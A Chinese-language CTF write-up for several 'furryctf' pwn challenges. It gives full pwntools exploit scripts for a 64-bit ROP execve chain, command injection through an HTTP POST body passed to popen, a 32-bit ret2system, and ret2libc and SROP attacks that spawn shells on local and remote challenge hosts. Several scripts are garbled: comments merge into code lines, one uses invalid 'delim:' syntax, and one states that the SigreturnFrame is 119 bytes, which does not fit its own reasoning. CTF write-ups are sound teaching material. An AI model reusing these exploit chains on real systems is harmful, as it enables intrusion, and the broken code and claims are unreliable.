# 福瑞ctf

# Pwn

## Nosystem

main函数有栈溢出

- `__isoc99_scanf("%[^\n]%*c", v4)` 无长度限制，可向`v4[64]`缓冲区写入任意长度数据，覆盖栈上的返回地址，触发 ROP。

- 栈偏移计算：`v4`缓冲区起始地址为`rbp-0x40`，因此需填充 `0x40` 字节填满缓冲区，再填充 `8` 字节覆盖 64 位程序的保存`rbp`，后续内容即可覆盖返回地址。

```C++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4[64]; // [rsp+0h] [rbp-40h] BYREF  // 64字节缓冲区

  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 1, 0LL);
  puts("Hey, my boss told me do NOT write variables outside the function. zwz");
  puts("SO I write an array outside haha~ nwn");
  puts("Don't you think so?");
  __isoc99_scanf("%[^\n]%*c", v4);  // 漏洞点：无长度限制读入，触发栈溢出
  puts("Oh, maybe you're looking for some secrets, but actually,nothing.");
  printf("Maybe you're looking for system() or /bin/sh?");
  return 0;
}
```

程序名为`nosystem`，说明**程序中没有直接可用的****`system`****函数**（或无法直接调用），因此需要用「Linux 系统调用（execve）」替代`system("/bin/sh")`的功能：

- `system("/bin/sh")`的本质是调用`execve("/bin/sh", NULL, NULL)`启动 shell；

- 64 位 Linux 下，可通过手动构造寄存器参数 \+ 触发`syscall`指令，直接调用 execve 系统调用（即 “中断调用”），效果等价于 system，但无需依赖程序中的 system 函数。

- 而 “利用 scanf 读入 /bin/sh 字符串”：程序中没有现成的`/bin/sh`字符串（或无法直接引用），因此需要通过`scanf`将我们输入的`/bin/sh`写入到内存的**可写区域**（`buf2=0x404080`），供 execve 调用。

- flat是 pwntools 的核心函数，作用是将多个数据拼接成连续的字节流（自动适配 64 位小端序，把地址 / 数据转成字节串）。

### 二、64 位 Linux 系统调用规则

要构造 execve 系统调用，需满足以下寄存器要求（AMD64 Syscall Convention）：

### 三、关键问题 想要的 pop gadget 

我们 “想要” 的 pop gadget

构造系统调用需要**直接给 rax/rdi/rsi/rdx 赋值**，理想的 gadget 是：

- `pop rdi; ret`（给 rdi 赋值）；

- `pop rsi; ret`（给 rsi 赋值）；

- `pop rdx; ret`（给 rdx 赋值）；

- `pop rax; ret`（给 rax 赋值）。

实际只有这些 gadget：

结论：**缺少直接给 rax、rdx 赋值的 pop gadget**，因此需要用「间接方式」（pop r14/r15 \+ mov gadget）给 rax/rdx 赋值。

### 四、关键问题 2：mov gadget 

mov gadget 的本质

mov gadget 是包含`mov`指令的 ROP 片段，作用是**将一个寄存器的值转移到另一个寄存器**（比如`mov rax, r14` = 把 r14 的值赋给 rax）。

为什么需要 mov gadget？

因为没有`pop rax; ret`和`pop rdx; ret`，只能：

- 先通过`pop r14; pop r15; ret`给 r14/r15 赋值；

- 再通过 mov gadget 把 r14→rax、r15→rdx（间接实现给 rax/rdx 赋值）。

找的是哪类 mov gadget？

从 ROPgadget 结果中，找到关键的`0x40116e: mov rax, r14; mov rdx, r15; ret`：

- `mov rax, r14`：把 r14 的值（我们提前设为 59）赋给 rax（系统调用号）；

- `mov rdx, r15`：把 r15 的值（我们提前设为 0）赋给 rdx（execve 第三个参数）；

- `ret`：正常返回，继续执行下一个 gadget。

### 五\.exp

```Python
from pwn import *

# 启动目标程序（本地测试用process，远程用remote("ip", 端口)）
sh = process("./nosystem")

# 配置上下文（64位Linux，小端序，匹配程序环境）
context.arch = 'amd64'
context.os = 'linux'
context.endian = 'little'

# 从ROPgadget扫描结果中提取的关键地址和gadget
rdi = 0x0000000000401353        # pop rdi; ret
rsir15 = 0x0000000000401351     # pop rsi; pop r15; ret
scanf = 0x0000000000401060      # scanf@PLT（调用scanf函数）
buf2 = 0x0000000000404080       # 可写内存地址（存储/bin/sh）
formats = 0x00000000004020A2    # 格式化字符串"%s"的地址
r14r15 = 0x0000000000401350     # pop r14; pop r15; ret
raxrdx = 0x000000000040116e     # mov rax, r14; mov rdx, r15; ret
syscall = 0x0000000000401231    # syscall指令地址

# 构造ROP payload（flat函数自动拼接、适配64位小端序）
payload = flat([
    # 1. 栈溢出基础填充：填满v4缓冲区 + 覆盖保存的rbp
    b'a'*0x40,          # 填满v4[64]缓冲区（rbp-0x40到rbp）
    b'bbbbbbbb',        # 覆盖64位保存的rbp（8字节，任意填充即可）
    
    # 2. 第一步：调用scanf("%s", buf2)，读入/bin/sh到buf2
    rdi,                # 执行pop rdi; ret → 给scanf第一个参数赋值
    formats,            # rdi = "%s"（格式化字符串地址，scanf第一个参数）
    rsir15,             # 执行pop rsi; pop r15; ret → 给scanf第二个参数赋值
    buf2,               # rsi = buf2（可写内存地址，scanf第二个参数）
    0xdeadbeef,         # r15 = 任意值（占位，无实际作用）
    scanf,              # 调用scanf@PLT → 执行scanf("%s", buf2)
    
    # 3. 第二步：构造execve系统调用的寄存器参数
    r14r15,             # 执行pop r14; pop r15; ret → 给r14、r15赋值（间接给rax、rdx）
    59,                 # r14 = 59（execve的系统调用号，后续mov到rax）
    0,                  # r15 = 0（后续mov到rdx，execve第三个参数NULL）
    raxrdx,             # 执行mov rax, r14; mov rdx, r15; ret → rax=59，rdx=0
    rsir15,             # 执行pop rsi; pop r15; ret → 给rsi赋值（execve第二个参数）
    0,                  # rsi = 0（execve第二个参数argv=NULL）
    0xdeadbeef,         # r15 = 任意值（占位）
    rdi,                # 执行pop rdi; ret → 给rdi赋值（execve第一个参数）
    buf2,               # rdi = buf2（指向我们读入的/bin/sh）
    syscall             # 执行syscall → 触发execve系统调用，启动/bin/sh
])

# 发送payload，触发栈溢出
sh.recv()                       # 接收程序输出的提示信息（避免读入干扰）
sh.sendline(payload)            # 发送构造好的ROP payload
sh.sendline(b"/bin/sh")         # 给scanf传入/bin/sh，写入buf2

# 拿到交互式shell
sh.interactive()
```

核心逻辑：用pop r14/r15 \+ mov gadget 绕开 “无 pop rax/rdx” 的限制，完成所有寄存器赋值，最终触发系统调用，启动 shell。

3. 运行流程梳理（从发送 payload 到拿到 shell）

脚本启动程序，发送 payload，触发 main 函数的栈溢出，覆盖返回地址；

程序执行 ROP 链，先调用scanf\("%s", buf2\)，等待输入；

脚本发送/bin/sh，scanf 将其写入buf2=0x404080；

ROP 链继续执行，完成 execve 系统调用的所有寄存器赋值；

执行syscall，触发execve\("/bin/sh", NULL, NULL\)，启动交互式 shell；

脚本调用sh\.interactive\(\)，获取 shell 控制权，可执行任意命令（如cat /flag）。





## POST

webpwn

目标程序是一个监听 8080 端口的简易 HTTP 服务器（C\+\+ 编写），支持处理 GET/POST 请求：

- GET `/` 请求返回欢迎页面；

- POST 请求会提取请求体内容，通过`popen`直接执行系统命令并返回输出；

- 其他 GET 请求返回`Not Found`。核心漏洞是**POST 请求体无过滤命令执行**，可直接执行任意系统命令读取 flag。

核心漏洞（

服务器处理 POST 请求的关键逻辑：

```C++
// 找到HTTP请求头和请求体的分隔符 \r\n\r\n
v16 = std::string::find(v22, "\r\n\r\n", 0LL);
if ( v16 != -1 ) {
    // 截取请求体（分隔符后的数据）
    std::string::substr(v23, v22, v16 + 4, -1LL);
    // 直接执行请求体内容（无任何过滤！）
    stream = popen(std::string::c_str(v23), "r");
    // 读取命令输出并返回给客户端
    while ( fgets(v25, 4096, stream) )
        std::string::operator+=(v21, v25);
}
```

`popen`直接执行用户可控的请求体内容，无输入过滤 / 转义，属于严重的命令执行漏洞。

漏洞利用思路

1. **通信基础**：目标服务器监听 8080 端口，需通过 TCP 连接发送符合 HTTP 规范的 POST 请求；

2. **触发漏洞**：构造以`POST `开头的 HTTP 请求，让服务器进入 POST 处理分支；

3. **命令执行**：在请求体中写入`cat /flag`（CTF 常见读取 flag 命令）；

4. **获取结果**：接收服务器返回的响应，提取包含`flag{}`的内容。

Exploit 



```Python
from pwn import *

# 配置调试日志（打印发送/接收的原始数据，方便调试）
context.log_level = 'debug'

# 1. 连接目标服务器（IP+端口）
io = remote("127.0.0.1", 8080)

# 2. 构造符合HTTP规范的POST请求（核心）
payload = (
    "POST / HTTP/1.1\r\n"          # POST请求行（触发POST分支）
    "Host: 127.0.0.1\r\n"          # HTTP/1.1规范要求的Host头
    "Content-Length: 9\r\n"        # 请求体长度（cat /flag\n 共9字节）
    "Connection: close\r\n"        # 执行完关闭连接，避免阻塞
    "\r\n"                         # 请求头与请求体的分隔符（服务器靠这个找命令）
    "cat /flag\n"                  # 要执行的命令（读取flag文件）
)

# 3. 发送构造好的请求
io.send(payload)

# 4. 接收服务器响应（超时2秒，避免无限等待）
response = io.recvall(timeout=2).decode(errors="ignore")

# 5. 打印完整响应（调试用）
print("=== 服务器完整响应 ===")
print(response)

# 6. 提取flag（CTF中flag通常以flag{开头）
print("\n=== 提取Flag ===")
for line in response.splitlines():
    if "flag{" in line:
        print("[*] Got flag:", line)
        break

# 关闭连接
io.close()
```

关键部分解析

## Signin

32位，no pie

打开ida 发现gk函数有栈溢出

```C++
ssize_t gk(void)
{
  int v0; // eax
  int v1; // eax
  int v2; // eax
  char s[100]; // [esp+18h] [ebp-C0h] BYREF
  char buf[24]; // [esp+7Ch] [ebp-5Ch] BYREF
  struct tm tp; // [esp+94h] [ebp-44h] BYREF
  time_t timer; // [esp+C0h] [ebp-18h] BYREF
  time_t time1; // [esp+C4h] [ebp-14h]
  struct tm *v9; // [esp+C8h] [ebp-10h]
  int v10; // [esp+CCh] [ebp-Ch]

  timer = time(0);
  v9 = localtime(&timer);
  memset(&tp, 0, sizeof(tp));
  tp = *v9;
  tp.tm_mon = 5;                                // tm结构体
  tp.tm_mday = 7;
  memset(&tp, 0, 12);                           // // memset(地址, 填充值, 长度)：内存初始化函数，这里把tp的所有字节设为0
  time1 = mktime(&tp);                          // tm 结构体转时间戳
  v10 = (int)(difftime(time1, timer) / 86400.0);// 计算两个时间戳的差值（秒）
  if ( v10 < 0 )
  {
    ++tp.tm_year;
    time1 = mktime(&tp);
    v10 = (int)(difftime(time1, timer) / 86400.0);
  }
  strftime(s, 0x64u, "%c", v9);                 // 格式化时间为字符串
  v0 = std::operator<<<std::char_traits<char>>((int)&std::cout, (int)s);// 输出，这是cout<<的底层调用方式，新手平时写cout<<s即可
  std::ostream::operator<<(v0, (int)&std::endl<char,std::char_traits<char>>);
  v1 = std::operator<<<std::char_traits<char>>((int)&std::cout, (int)"There are still ");
  v2 = std::ostream::operator<<(v1, v10);
  std::operator<<<std::char_traits<char>>(v2, (int)" days until the college entrance exam\n");
  std::operator<<<std::char_traits<char>>((int)&std::cout, (int)"What preparations have you made?\n");
  std::ostream::flush((std::ostream *)&std::cout);// 刷新输出缓冲区（等价于cout << flush;），确保内容立刻显示到控制台
  close(1);
  return read(0, buf, 0x68u);//栈溢出
}
```

上面计算当前时间到每年 6 月 7 日（高考）的剩余天数，最后返回读入的buf0x68字节

buf到保存的ebp的偏移 = \(ebp \+ 0\) \- \(ebp \- 0x5C\) = 0x5C（92字节）（0x60\)

找到0x0804A9ED（system 地址）`0x0804c2ba`（/bin/sh 地址）

返回到system函数，再传参

```Python
from pwn import *
io = process("/home/fofa/p")
io.sendlineafter(delim: "5.Bye", data:'4')
payload = b'a'*0x60+p32(0x0804A9ED)+p32(0x0804c2ba)
#gdb.attach(io)
io.sendlineafter( delim: "What preparations have you made?",payload)
io.sendline("exec 1>&2")
io.interactive()
```











## ret2vdso\_x32

### retlibc 

**题目名称**：ret2vdso\_x32
**考察知识点**：Stack Overflow、Ret2Libc、ROP
**难度**：中等偏易

题目分析

checksec 检查

首先检查程序的保护机制：

codeText

```Plain Text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found  <-- 易于栈溢出
NX:         NX enabled       <-- 栈不可执行，必须用 ROP
PIE:        No PIE           <-- 代码段地址固定，ROP gadget 易找
```

逆向分析

使用 IDA 或反汇编工具查看伪代码：

```Plain Text
ssize_t pwnme(){
  char v1[256]; // [esp+Ch] [ebp-10Ch]
  
  write(1, &unk_804A008, 2u); // 输出提示符 "> "return read(0, v1, 1024u);  // 漏洞点
}
```

**漏洞点**：`read` 函数读取 1024 字节到只有 256 字节大小的 `v1` 缓冲区中，存在明显的栈溢出漏洞。

**特殊信息**：

1. 虽然题目名字叫 `ret2vdso`，通常暗示需要利用 vDSO 进行系统调用（SROP等），但题目同时也提供了 Libc 环境。

2. 通过静态分析发现数据段 `.data` \(地址 `0x0804C020`\) 处自带了字符串 `"/bin/sh"`，这大大简化了利用过程，无需在 Libc 中搜寻字符串。

利用思路 \(Ret2Libc\)

由于开启了 NX 保护，无法执行 Shellcode。虽然没有开启 PIE，但 Libc 的基址是随机的（ASLR）。我们的策略是标准的 **Ret2Libc**：

1. **计算偏移**：

    - `v1` 距离 `ebp` 的偏移是 `0x10c` \(268字节\)。

    - 加上 saved ebp \(4字节\)，覆盖返回地址的 Padding 为 **272 字节**。

2. **构造 ROP 链 \(Stage 1: Leak Libc\)**：

    - 利用 `write` 函数泄露 GOT 表中 `read` 函数的真实地址。

    - 泄露后，将返回地址设置回 `pwnme` 函数开头，以便程序不崩溃，允许我们进行第二次输入。

    - Payload 结构：`Padding + write_plt + pwnme_addr + 1(stdout) + read_got + 4(len)`。

3. **计算基址**：

    - `Libc_Base = Leak_Read_Addr - Libc_Read_Offset`。

    - `System_Addr = Libc_Base + System_Offset`。

4. **Get Shell \(Stage 2\)**：

    - 再次溢出，直接调用 `system("/bin/sh")`。

    - Payload 结构：`Padding + system_addr + dummy_ret + bin_sh_static_addr`。

Exploit 

```Python
from pwn import *

# ================= 配置部分 =================
binary_name = './ret2vdso_x32'
context.binary = binary_name
context.log_level = 'info' # 调试时可改为 debug
context.arch = 'i386'# 远程连接# io = process(binary_name)
io = remote('ctf.furryctf.com', 36150)

# 加载 ELF 和 Libc
elf = ELF(binary_name)
# 远程环境通常会自动加载匹配的 libc，或者手动指定题目提供的 libc
libc = elf.libc 

# ================= 关键地址 =================# 偏移量计算: 0x10c (buffer) + 4 (ebp) = 272
offset = 272# 题目自带的静态 /bin/sh 地址
bin_sh_static = 0x0804C020 

# ================= Stage 1: 泄露 Libc 地址 =================
log.info("Stage 1: Leaking libc address...")

# 构造 Payload 1# write(1, read_got, 4) -> return to pwnme
payload1 = flat([
    b'A' * offset,
    elf.plt['write'],       # 调用 write 函数
    elf.symbols['pwnme'],   # call write 后的返回地址：回到 pwnme 重新利用1,                      # write 参数1: fd (stdout)
    elf.got['read'],        # write 参数2: buf (指向 read@got)4                       # write 参数3: len
])

# 接收程序启动时的提示符 "> "
io.recvuntil(b'> ')

# 发送 Payload 1
io.sendline(payload1)

# 接收泄露的地址 (4字节)
leak_data = io.recv(4)
read_addr = u32(leak_data)
log.success(f"Leaked read@GLIBC: {hex(read_addr)}")

# 计算 Libc 基址
libc.address = read_addr - libc.symbols['read']
log.success(f"Libc Base: {hex(libc.address)}")

# ================= Stage 2: Get Shell =================
log.info("Stage 2: Calling system('/bin/sh')...")

system_addr = libc.symbols['system']

# 构造 Payload 2# system("/bin/sh")
payload2 = flat([
    b'A' * offset,
    system_addr,    # 调用 system0xdeadbeef,     # system 的返回地址 (随意填)
    bin_sh_static   # system 参数1: /bin/sh 的静态地址
])

# 因为返回了 pwnme，程序会再次输出 "> "，先接收掉
io.recvuntil(b'> ')

# 发送 Payload 2
io.sendline(payload2)

# 获取交互 Shell
io.interactive()
```

运行结果

脚本成功泄露了地址并拿到了 Shell，Flag 如下：

```Plain Text
[*] Stage 1: Leaking libc address...
[+] Leaked read address: 0xf7e7d980
[+] Libc Base: 0xf7d67000
[*] Stage 2: Calling system('/bin/sh')...
[*] Switching to interactive mode
$ cat flag
POFP{3078775d-5317-40f1-8de2-82b28917781e}
```

0x05 总结

虽然题目名为 `ret2vdso`，可能旨在引导通过 vDSO 进行 syscall 调用（例如在没有 `system` 函数的情况下），但由于远程环境 Libc 完整且存在 `system` 函数，直接使用经典的 Ret2Libc 攻击路径更为简单稳定。题目给出的静态 `/bin/sh` 字符串也大大降低了利用难度。

当然可以。题目名称是 `ret2vdso`，这其实是一个强烈暗示，**预期解法（Intended Solution）** 很可能就是利用系统调用相关的技术，比如 **SROP \(Sigreturn Oriented Programming\)**。

虽然通常的 Ret2Libc 更简单，但 SROP 是一种非常优美且强大的攻击方式，特别是在 32 位系统下。

### SROP版

SROP 的核心条件是：

1. **栈溢出**：我们需要控制栈来布置 ROP 链。（本题满足，溢出很大）

2. **系统调用 gadget**：我们需要能执行 `int 0x80` 或 `syscall` 的指令。（Libc 中到处都是，vDSO 中也有）

3. **控制 EAX**：我们需要将寄存器 `EAX` 设置为 `119` \(x86 32位的 `sys_sigreturn` 系统调用号\)。

    - `read` 函数的返回值是读取的字节数，它会保存在 `EAX` 中。

    - 我们可以构造一个 ROP，调用 `read` 读取正好 **119** 字节的数据，`read` 返回后 `EAX` 就会变成 119。

SROP 攻击路径

1. **泄露 Libc**：获取 Libc 基址（为了找到 `int 0x80` gadget 和 `environ` 指针）。

2. **泄露 Stack 地址**：SROP 需要将伪造的寄存器上下文（SigreturnFrame）写入栈中，并让程序跳转过去执行。因为 `sigreturn` 会恢复 `ESP`，我们需要知道准确的栈地址才能构建 Frame。

    - 利用 Libc 中的全局变量 `environ`，它存储着栈地址。我们打印它就能算出当前栈的位置。

3. **执行 SROP**：

    - 构造 ROP：调用 `read(0, stack_target, 119)`。

    - `read` 的返回地址设为 `int 0x80` gadget。

    - 发送的内容是伪造的 `SigreturnFrame`（包含 `execve("/bin/sh", 0, 0)` 的寄存器状态）。

    - `read` 读完 119 字节 \-\> `EAX=119` \-\> `ret` 到 `int 0x80` \-\> 触发 `sys_sigreturn` \-\> 寄存器被我们伪造的 Frame 覆盖 \-\> Get Shell。

---

SROP 攻击脚本 \(exp\.py\)

```Python
from pwn import *

# ================= 配置部分 =================
binary_name = './ret2vdso_x32'
context.binary = binary_name
context.log_level = 'info'
context.arch = 'i386'# 远程打靶# io = process(binary_name)
io = remote('ctf.furryctf.com', 36150)

elf = ELF(binary_name)
libc = elf.libc # 远程会自动匹配，或者你手动加载提供的libc# ================= 辅助函数 =================
offset = 272
bin_sh_static = 0x0804C020def start_pwnme():# 每次 pwnme 都会先输出2字节乱码，封装一下处理函数
    io.recvuntil(b'> ')

# ================= Stage 1: 泄露 Libc =================
log.info("Stage 1: Leaking Libc address...")

start_pwnme()

# 常规 ROP: write(1, read_got, 4) -> return pwnme
payload1 = flat([
    b'A' * offset,
    elf.plt['write'],
    elf.symbols['pwnme'],
    1,
    elf.got['read'],
    4
])

io.sendline(payload1)
libc.address = u32(io.recv(4)) - libc.symbols['read']
log.success(f"Libc Base: {hex(libc.address)}")

# 搜索 int 0x80 gadget
int80_addr = next(libc.search(asm('int 0x80')))
log.success(f"int 0x80 gadget: {hex(int80_addr)}")

# ================= Stage 2: 泄露 Stack 地址 =================
log.info("Stage 2: Leaking Stack address via environ...")
# SROP 需要知道我们要把 Frame 写在栈的哪里，所以需要泄露栈地址# libc.symbols['environ'] 里存的是指向环境变量的栈指针

start_pwnme()

# ROP: write(1, libc.environ, 4) -> return pwnme
payload2 = flat([
    b'A' * offset,
    elf.plt['write'],
    elf.symbols['pwnme'],
    1,
    libc.symbols['environ'],
    4
])

io.sendline(payload2)
stack_leak = u32(io.recv(4))
log.success(f"Stack Leak (environ): {hex(stack_leak)}")

# 计算我们写入数据的栈地址# 调试得出的经验值：environ 指针距离 v1 缓冲区的偏移通常是固定的# 在 pwnme 函数的 read 调用时，esp 大约在 environ - 0x100 左右的位置# 我们直接把 Frame 写在泄露出的栈地址稍低一点的地方比较安全
target_stack_addr = stack_leak - 0x200
log.info(f"Target Stack Address for Frame: {hex(target_stack_addr)}")

# ================= Stage 3: SROP Get Shell =================
log.info("Stage 3: Triggering SROP...")

start_pwnme()

# 构造 Sigreturn Frame
frame = SigreturnFrame()
frame.eax = 0xb           # sys_execve
frame.ebx = bin_sh_static # 参数1: /bin/sh (题目自带)
frame.ecx = 0             # 参数2: NULL
frame.edx = 0             # 参数3: NULL
frame.eip = int80_addr    # 执行完 sigreturn 后，EIP 指向 int 0x80 执行 execve
frame.esp = target_stack_addr # 避免栈崩溃# 将 frame 转换为字节流
frame_bytes = bytes(frame)

# 构造 ROP 链# 1. 调用 read(0, target_stack_addr, 0x100)# 2. read 的返回地址设置为 int 0x80# 3. 我们发送的数据长度正好是 119 (len(frame_bytes))# 4. read 返回时 EAX = 119# 5. 跳转到 int 0x80，触发 sys_sigreturn# 6. 内核从 stack 读取 frame，恢复寄存器 -> 获得 shell

payload3 = flat([
    b'A' * offset,
    elf.plt['read'],      # 调用 read
    int80_addr,           # read 的返回地址：int 0x800,                    # read arg1: fd
    target_stack_addr,    # read arg2: buf (把 Frame 读到哪里)len(frame_bytes)      # read arg3: len (读取长度 = Frame长度)
])

io.sendline(payload3)
time.sleep(0.1) # 稍等一下让 read 准备好# 发送伪造的 Frame，长度正好是 119
io.send(frame_bytes)

io.interactive()
```

---

### 

ret2vdso\_x32 \(SROP \)

**题目信息**

- **Arch**: x86 \(32\-bit\)

- **Protection**: NX Enabled, No PIE\.

- **Hint**: 题目名为 `ret2vdso`，且为 32 位程序，强烈暗示使用 **Sigreturn Oriented Programming \(SROP\)** 或利用 vDSO 中的 syscall gadget。

题目分析

程序存在显而易见的栈溢出漏洞：

```C
ssize_t pwnme() {
    char v1[256];
    write(1, "> ", 2);
    return read(0, v1, 1024); // 溢出
}
```

常规解法是 Ret2Libc。但本 Writeup 将演示更符合题意的 **SROP** 解法。

原理分析 \(SROP\)

在 Linux x86 系统中，系统调用号 **119** 对应 `sys_sigreturn`。
当发生系统调用中断（如 `int 0x80`）且 `EAX=119` 时，内核会从当前栈顶读取一个 `SigreturnFrame` 结构体，并将该结构体中的值恢复到所有寄存器中（包括 EIP, ESP, EAX 等）。

我们可以利用这一点：

1. **构造上下文**：伪造一个 Frame，其中 `EAX=11` \(execve\), `EBX="/bin/sh"`, `EIP=int 0x80`。

2. **触发 Sigreturn**：

    - 利用 `read` 函数读取输入。`read` 返回读取的字节数到 `EAX`。

    - 如果我们发送的数据长度恰好等于 `sizeof(SigreturnFrame)`（32位下通常是 119 字节），`read` 返回后 `EAX` 就变成了 119。

    - 将 `read` 的返回地址覆盖为 `int 0x80` 指令的地址。

    - 这样 `read` 结束后会立即执行 `int 0x80`，此时 `EAX=119`，触发 SROP，执行我们在栈上伪造的 execve 调用。

利用步骤

Stage 1: 泄露信息

SROP 需要知道栈的具体地址来放置 Frame。

1. **Leak Libc Base**: 通过 `write` 泄露 GOT 表中的 `read` 地址。

2. **Leak Stack Addr**: 计算出 Libc 中的 `environ` 符号地址（它存有环境变量的栈地址），再次利用 `write` 打印出 `environ` 的值，从而得到栈地址。

Stage 2: 构造 Payload

1. 计算目标栈地址（`Stack_Target`）。

2. 构造 ROP 链：`read(0, Stack_Target, 119)`。

3. 设置 `read` 的 Return Address 为 Libc 中的 `int 0x80` gadget 地址。

4. 发送 payload 触发溢出。

Stage 3: 发送 Frame

1. 程序执行到 ROP 中的 `read` 时暂停等待输入。

2. 发送伪造好的 `SigreturnFrame`（包含 `execve("/bin/sh")`），长度正好是 119。

3. `read` 读完返回 \-\> `EAX` 变为 119 \-\> 跳转到 `int 0x80` \-\> 触发 `sigreturn` \-\> 寄存器被修改 \-\> 执行 Shell。

0x04 总结

相比于传统的 Ret2Libc 需要精心寻找特定的 ROP gadgets 来传递参数（尤其是 64 位），SROP 只要能控制栈并触发 `sigreturn`，就能一次性控制所有寄存器，是一种非常优雅的利用技术。题目提供的静态 `/bin/sh` 字符串更是锦上添花。

